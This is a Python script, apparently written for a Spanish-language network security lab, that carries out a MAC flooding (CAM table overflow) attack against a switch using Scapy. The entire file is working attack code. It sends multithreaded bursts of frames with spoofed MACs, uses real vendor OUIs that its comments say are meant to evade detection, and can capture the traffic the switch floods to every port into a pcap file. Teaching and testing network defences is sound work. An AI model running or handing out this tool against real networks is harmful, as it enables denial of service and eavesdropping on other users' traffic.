#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════╗
║              ATAQUE MAC FLOODING (CAM Table Overflow)           ║
║              Seguridad de Redes — Laboratorio #5                ║
╚══════════════════════════════════════════════════════════════════╝

Descripción:
    Inunda la tabla CAM (Content Addressable Memory) del switch
    con miles de entradas MAC falsas hasta agotarla. Cuando la
    tabla CAM se llena, el switch entra en modo FAIL-OPEN y
    reenvía tramas a TODOS los puertos (como un hub), permitiendo
    al atacante capturar el tráfico de toda la red.

Mecanismo:
    1. Se generan MACs únicas y aleatorias
    2. Se envían tramas Ethernet con esas MACs como origen
    3. El switch aprende cada MAC y la asocia al puerto del atacante
    4. La tabla CAM se satura (típicamente 8K-16K entradas en Cisco)
    5. El switch actúa como hub → captura pasiva del tráfico

Requisitos:
    pip install scapy
    Ejecutar como root

Uso:
    sudo python3 mac_flooding.py -i eth0
    sudo python3 mac_flooding.py -i eth0 -c 10000 -d 0 -t 5
"""

import argparse
import os
import random
import sys
import time
from threading import Thread, Event, Lock

try:
    from scapy.all import Ether, sendp, conf, sniff
except ImportError:
    print("[!] Instalar Scapy: pip install scapy")
    sys.exit(1)


# ─── Generación de MACs ───────────────────────────────────────────────────────

class MACGenerator:
    """
    Generador de MACs únicas con OUIs realistas de fabricantes
    conocidos para evadir filtros básicos de detección.
    """
    # OUIs reales de fabricantes comunes
    REAL_OUIS = [
        "00:0c:29",  # VMware
        "00:50:56",  # VMware
        "08:00:27",  # VirtualBox
        "52:54:00",  # QEMU/KVM
        "00:1a:a0",  # Dell
        "00:1b:21",  # Intel
        "00:23:ae",  # Cisco-Linksys
        "f8:75:a4",  # Apple
        "3c:15:c2",  # Apple
        "00:26:b9",  # Dell
        "74:d4:35",  # Giga-Byte
        "00:16:3e",  # Xensource
    ]

    def __init__(self):
        self._seen = set()
        self._lock = Lock()

    def generate(self, realistic: bool = True) -> str:
        """Genera MAC única. Con realistic=True usa OUIs reales."""
        with self._lock:
            for _ in range(1000):  # max intentos
                if realistic and self.REAL_OUIS:
                    oui = random.choice(self.REAL_OUIS)
                    suffix = ':'.join(
                        f'{random.randint(0, 255):02x}'
                        for _ in range(3)
                    )
                    mac = f"{oui}:{suffix}"
                else:
                    raw = [random.randint(0, 255) for _ in range(6)]
                    raw[0] &= 0xFE  # unicast
                    mac = ':'.join(f'{b:02x}' for b in raw)

                if mac not in self._seen:
                    self._seen.add(mac)
                    return mac

            # Si no encuentra único, genera completamente al azar
            raw = os.urandom(6)
            return ':'.join(f'{b:02x}' for b in raw)

    @property
    def total_generated(self) -> int:
        with self._lock:
            return len(self._seen)


# ─── Constructor de paquetes ──────────────────────────────────────────────────

def build_frame(src_mac: str, dst_mac: str = "ff:ff:ff:ff:ff:ff") -> bytes:
    """
    Construye trama Ethernet mínima válida (payload de relleno).
    El switch aprende la MAC de origen independientemente del contenido.
    """
    # Payload aleatorio de tamaño mínimo (46 bytes para frame válido)
    payload = bytes([random.randint(0, 255) for _ in range(46)])
    return Ether(src=src_mac, dst=dst_mac) / payload


# ─── Motor del ataque ─────────────────────────────────────────────────────────

def stats_printer(counter: list, mac_gen: MACGenerator, stop_event: Event) -> None:
    start = time.time()
    while not stop_event.is_set():
        elapsed = time.time() - start
        pps = counter[0] / elapsed if elapsed > 0 else 0
        print(f"\r[*] Tramas: {counter[0]:>8,} | "
              f"MACs únicas: {mac_gen.total_generated:>7,} | "
              f"Rate: {pps:>8.0f} pkt/s | "
              f"T: {elapsed:.0f}s", end='', flush=True)
        time.sleep(0.3)


def capture_overflow_traffic(iface: str, stop_event: Event, out_file: str) -> None:
    """
    Una vez saturada la CAM, captura tráfico que ahora el switch
    reenvía a todos los puertos (modo hub).
    """
    from scapy.all import wrpcap
    captured = []

    def handler(pkt):
        captured.append(pkt)
        if len(captured) % 100 == 0 and captured:
            wrpcap(out_file, captured)

    print(f"\n[*] Capturando tráfico en modo promiscuo → {out_file}")
    sniff(
        iface=iface,
        prn=handler,
        store=False,
        stop_filter=lambda _: stop_event.is_set()
    )
    if captured:
        wrpcap(out_file, captured)
        print(f"\n[+] Tráfico capturado: {len(captured)} paquetes → {out_file}")


def sender_worker(
    worker_id: int,
    iface: str,
    mac_gen: MACGenerator,
    counter: list,
    lock: Lock,
    stop_event: Event,
    target_count: int,
    delay: float,
    burst_size: int,
    verbose: bool
) -> None:
    """
    Worker de envío. Genera y envía tramas en ráfagas para maximizar
    la tasa sin saturar el bus.
    """
    conf.verb = 0
    batch = []

    while not stop_event.is_set():
        with lock:
            if target_count > 0 and counter[0] >= target_count:
                break

        # Construir ráfaga
        batch.clear()
        for _ in range(burst_size):
            mac = mac_gen.generate(realistic=True)
            batch.append(build_frame(mac))

        try:
            sendp(batch, iface=iface, verbose=0)
            with lock:
                counter[0] += len(batch)
            if verbose:
                print(f"\n[W{worker_id}] Ráfaga: {len(batch)} tramas enviadas")
        except Exception as e:
            if verbose:
                print(f"\n[!] Error worker {worker_id}: {e}")

        if delay > 0:
            time.sleep(delay)


def run_attack(
    iface: str,
    count: int,
    delay: float,
    num_threads: int,
    burst_size: int,
    capture: bool,
    capture_file: str,
    verbose: bool
) -> None:
    """Ejecuta el ataque MAC Flooding con monitoreo y captura opcional."""
    conf.verb = 0
    mac_gen    = MACGenerator()
    counter    = [0]
    lock       = Lock()
    stop_event = Event()

    print(f"""
╔══════════════════════════════════════════╗
║       MAC Flooding — Iniciando           ║
╠══════════════════════════════════════════╣
║  Interfaz   : {iface:<26} ║
║  Objetivo   : {'∞' if count == 0 else str(count) + ' tramas':<26} ║
║  Hilos      : {num_threads:<26} ║
║  Ráfaga     : {burst_size} tramas/burst{'':<15} ║
║  Captura    : {'Sí → ' + capture_file if capture else 'No':<26} ║
╚══════════════════════════════════════════╝
[*] Tip: La tabla CAM de Cisco 2960 tiene ~8,192 entradas
[!] Presiona Ctrl+C para detener
""")

    # Hilos
    threads = [
        Thread(target=stats_printer,
               args=(counter, mac_gen, stop_event), daemon=True)
    ]

    for i in range(num_threads):
        threads.append(Thread(
            target=sender_worker,
            args=(i, iface, mac_gen, counter, lock, stop_event,
                  count, delay, burst_size, verbose),
            daemon=True
        ))

    if capture:
        threads.append(Thread(
            target=capture_overflow_traffic,
            args=(iface, stop_event, capture_file),
            daemon=True
        ))

    try:
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    except KeyboardInterrupt:
        print("\n\n[*] Ataque detenido.")
    finally:
        stop_event.set()
        time.sleep(0.5)
        print(f"\n[+] Resumen final:")
        print(f"    Tramas enviadas    : {counter[0]:,}")
        print(f"    MACs únicas usadas : {mac_gen.total_generated:,}")
        print(f"    Estimado tabla CAM : {'SATURADA' if mac_gen.total_generated > 8000 else 'PARCIALMENTE LLENA'}")


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Ataque MAC Flooding — satura la tabla CAM del switch"
    )
    parser.add_argument('-i', '--iface',   required=True, help='Interfaz de red')
    parser.add_argument('-c', '--count',   type=int, default=0,
                        help='Tramas totales a enviar (0=infinito)')
    parser.add_argument('-d', '--delay',   type=float, default=0,
                        help='Delay entre ráfagas (default: 0)')
    parser.add_argument('-t', '--threads', type=int, default=4,
                        help='Número de hilos (default: 4)')
    parser.add_argument('-b', '--burst',   type=int, default=50,
                        help='Tamaño de ráfaga por ciclo (default: 50)')
    parser.add_argument('--capture',       action='store_true',
                        help='Capturar tráfico tras saturar CAM')
    parser.add_argument('--capture-file',  default='cam_overflow_capture.pcap',
                        help='Archivo de captura PCAP')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Modo verbose')
    return parser.parse_args()


if __name__ == '__main__':
    if os.geteuid() != 0:
        print("[!] Ejecutar como root")
        sys.exit(1)

    args = parse_args()
    run_attack(
        args.iface, args.count, args.delay,
        args.threads, args.burst,
        args.capture, args.capture_file,
        args.verbose
    )
